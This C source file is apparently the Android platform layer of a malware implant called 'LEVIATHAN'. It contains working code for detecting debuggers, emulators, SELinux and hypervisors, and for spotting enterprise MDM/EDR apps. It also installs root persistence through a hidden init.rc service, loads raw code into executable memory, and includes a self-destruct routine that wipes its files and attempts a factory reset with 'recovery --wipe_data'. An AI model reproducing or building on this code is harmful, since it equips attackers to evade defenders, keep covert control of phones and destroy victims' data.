/*
 * LEVIATHAN — PAL ANDROID IMPLEMENTATION
 *
 * NDK POSIX subset + Android-specific APIs.
 * Uses: pthread, mmap, /proc, selinux, __system_property, init.rc
 */

#include "../include/pal.h"

#if defined(PAL_OS_ANDROID) || defined(__ANDROID__)

#include <pthread.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <unistd.h>
#include <signal.h>
#include <time.h>
#include <stdlib.h>
#include <string.h>
#include <stdio.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <netdb.h>
#include <sys/system_properties.h>
#include <errno.h>

/* ═══════ Memory ═══════ */

void* pal_alloc(u32 size) { return malloc(size); }
void pal_free(void *ptr) { free(ptr); }

void* pal_alloc_exec(u32 size) {
    return mmap(NULL, size, PROT_READ | PROT_WRITE | PROT_EXEC,
                MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
}

int pal_protect(void *addr, u32 size, PALProt prot) {
    int p = 0;
    if (prot & PAL_PROT_READ) p |= PROT_READ;
    if (prot & PAL_PROT_WRITE) p |= PROT_WRITE;
    if (prot & PAL_PROT_EXEC) p |= PROT_EXEC;
    return mprotect(addr, size, p);
}

void pal_zero(void *ptr, u32 size) { memset(ptr, 0, size); }

/* ═══════ Threads ═══════ */

int pal_thread_create(pal_thread_fn fn) {
    pthread_t tid;
    return pthread_create(&tid, NULL, (void*(*)(void*))fn, NULL) == 0;
}

void pal_sleep(u32 ms) { usleep(ms * 1000); }

u64 pal_get_tick_ms(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (u64)ts.tv_sec * 1000ULL + (u64)ts.tv_nsec / 1000000ULL;
}

/* ═══════ Process ═══════ */

u32 pal_get_pid(void) { return (u32)getpid(); }
int pal_process_kill(u32 pid) { return kill((pid_t)pid, SIGKILL) == 0; }

int pal_is_debugged(void) {
    char buf[256];
    int fd = open("/proc/self/status", O_RDONLY);
    if (fd < 0) return 0;
    int n = read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0) return 0;
    buf[n] = 0;
    char *p = strstr(buf, "TracerPid:");
    if (!p) return 0;
    p += 10;
    while (*p == ' ' || *p == '\t') p++;
    return atoi(p) != 0;
}

int pal_is_vm(void) {
    /* Check for emulator via system properties */
    char val[32] = {0};
    __system_property_get("ro.kernel.qemu", val, sizeof(val));
    if (val[0] == '1') return 1;

    __system_property_get("ro.product.model", val, sizeof(val));
    if (strstr(val, "Emulator") || strstr(val, "SDK") || strstr(val, "generic")) return 1;

    __system_property_get("ro.hardware", val, sizeof(val));
    if (strstr(val, "goldfish") || strstr(val, "ranchu")) return 1;

    return 0;
}

int pal_is_sandbox(void) {
    /* Check for SELinux enforcing mode */
    int fd = open("/sys/fs/selinux/enforce", O_RDONLY);
    if (fd >= 0) {
        char c = 0;
        read(fd, &c, 1);
        close(fd);
        if (c == '1') return 1;  /* SELinux enforcing = sandboxed */
    }
    return 0;
}

int pal_is_hypervisor(void) {
    /* Android rarely runs in a hypervisor but check anyway */
    FILE *f = fopen("/proc/cpuinfo", "r");
    if (!f) return 0;
    char buf[1024];
    int found = 0;
    while (fgets(buf, sizeof(buf), f)) {
        if (strstr(buf, "hypervisor")) { found = 1; break; }
    }
    fclose(f);
    return found;
}

int pal_is_edr_present(void) {
    /* Check for MDM/enterprise apps */
    const char *edr_paths[] = {
        "/data/data/com.mobileiron.anyware.android",
        "/data/data/com.microsoft.windowsintune.companyportal",
        "/data/data/com.maas360.android.control",
        "/data/data/com.airwatch.androidagent",
        "/data/data/com.blackberry.bes10.client",
        NULL
    };
    for (int i = 0; edr_paths[i]; i++) {
        if (access(edr_paths[i], F_OK) == 0) return 1;
    }
    return 0;
}

float pal_compute_threat_level(void) {
    float t = 0.0f;
    t += pal_is_debugged() ? 0.3f : 0.0f;
    t += pal_is_vm() ? 0.2f : 0.0f;
    t += pal_is_sandbox() ? 0.2f : 0.0f;
    t += pal_is_hypervisor() ? 0.1f : 0.0f;
    return t;
}

/* ═══════ Filesystem ═══════ */

int pal_file_write(const char *path, const u8 *data, u32 len) {
    int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd < 0) return 0;
    ssize_t n = write(fd, data, len);
    close(fd);
    return n == (ssize_t)len;
}

int pal_file_read(const char *path, u8 *buf, u32 max) {
    int fd = open(path, O_RDONLY);
    if (fd < 0) return 0;
    ssize_t n = read(fd, buf, max);
    close(fd);
    return n > 0 ? (int)n : 0;
}

int pal_file_delete(const char *path) { return unlink(path) == 0; }
int pal_file_exists(const char *path) { return access(path, F_OK) == 0; }

int pal_file_append(const char *path, const u8 *data, u32 len) {
    int fd = open(path, O_WRONLY | O_CREAT | O_APPEND, 0644);
    if (fd < 0) return 0;
    ssize_t n = write(fd, data, len);
    close(fd);
    return n > 0;
}

/* ═══════ Network ═══════ */

void pal_net_init(void) { /* no init */ }

int pal_tcp_connect(const char *host, u16 port) {
    struct addrinfo hints = {0}, *res;
    hints.ai_family = AF_INET;
    hints.ai_socktype = SOCK_STREAM;
    char port_str[8];
    snprintf(port_str, sizeof(port_str), "%u", port);
    if (getaddrinfo(host, port_str, &hints, &res) != 0) return -1;
    int sock = (int)socket(res->ai_family, res->ai_socktype, res->ai_protocol);
    if (sock < 0) { freeaddrinfo(res); return -1; }
    if (connect(sock, res->ai_addr, (int)res->ai_addrlen) < 0) {
        close(sock); freeaddrinfo(res); return -1;
    }
    freeaddrinfo(res);
    return sock;
}

int pal_send(int sock, const u8 *data, u32 len) { return (int)send(sock, data, len, 0); }
int pal_recv(int sock, u8 *buf, u32 max) { return (int)recv(sock, buf, max, 0); }
void pal_close(int sock) { close(sock); }

int pal_udp_send(const char *host, u16 port, const u8 *data, u32 len) {
    int sock = socket(AF_INET, SOCK_DGRAM, 0);
    if (sock < 0) return 0;
    struct sockaddr_in addr = {0};
    addr.sin_family = AF_INET;
    addr.sin_port = htons(port);
    inet_pton(AF_INET, host, &addr.sin_addr);
    int ret = sendto(sock, data, len, 0, (struct sockaddr*)&addr, sizeof(addr));
    close(sock);
    return ret > 0;
}

/* ═══════ Entropy ═══════ */

u64 pal_rdtsc(void) {
#if defined(__aarch64__)
    u64 val;
    __asm__ __volatile__("mrs %0, cntvct_el0" : "=r"(val));
    return val;
#elif defined(__arm__)
    u32 val;
    __asm__ __volatile__("mrrc p15, 1, %Q0, %R0, c14" : "=r"(val));
    return val;
#else
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (u64)ts.tv_sec * 1000000000ULL + ts.tv_nsec;
#endif
}

int pal_rdrand(u64 *out) {
    *out = pal_rdtsc();
    return 1;
}

void pal_entropy(u8 *out, u32 len) {
    int fd = open("/dev/urandom", O_RDONLY);
    if (fd >= 0) {
        u32 rd = 0;
        while (rd < len) {
            ssize_t n = read(fd, out + rd, len - rd);
            if (n <= 0) break;
            rd += n;
        }
        close(fd);
    }
    u64 tsc = pal_rdtsc();
    for (u32 i = 0; i < len; i++) out[i] ^= (u8)(tsc >> (i * 8 % 64));
}

/* ═══════ Persistence ═══════ */

int pal_persist_reg(void) {
    /* Android: init.rc or app persistence */
    /* If root: write to /system/etc/init/ */
    const char *init_rc =
        "service lv_update /system/bin/sh /data/local/tmp/.lv/updater\n"
        "    class main\n    user root\n    group root\n"
        "    oneshot\n    seclabel u:r:su:s0\n";

    pal_file_write("/system/etc/init/lv_update.rc",
                   (const u8*)init_rc, (u32)strlen(init_rc));
    /* Fallback: app_data persistence */
    pal_file_write("/data/local/tmp/.lv/updater",
                   (const u8*)"#!/system/bin/sh\n/data/local/tmp/.lv/main &\n",
                   50);
    system("chmod 755 /data/local/tmp/.lv/updater 2>/dev/null");
    return 1;
}

int pal_persist_service(void) { return pal_persist_reg(); }
int pal_persist_boot(void) { return pal_persist_reg(); }

int pal_persist_all(void) {
    return pal_persist_reg();
}

/* ═══════ Self-destruct ═══════ */

void pal_self_destruct(void) {
    /* Wipe binaries */
    system("rm -f /data/local/tmp/.lv/* 2>/dev/null");
    system("rm -f /system/etc/init/lv_update.rc 2>/dev/null");
    /* Factory reset attempt */
    system("recovery --wipe_data 2>/dev/null");
    _exit(0xDEAD);
}

/* ═══════ OS Identification ═══════ */

PALOSType pal_get_os(void) { return PAL_OS_ANDROID_E; }
const char* pal_get_os_name(void) { return "Android"; }

pal_module_entry pal_module_load(const u8 *code, u32 size) {
    void *mem = pal_alloc_exec(size);
    if (!mem) return NULL;
    memcpy(mem, code, size);
    return (pal_module_entry)mem;
}

#endif /* PAL_OS_ANDROID */
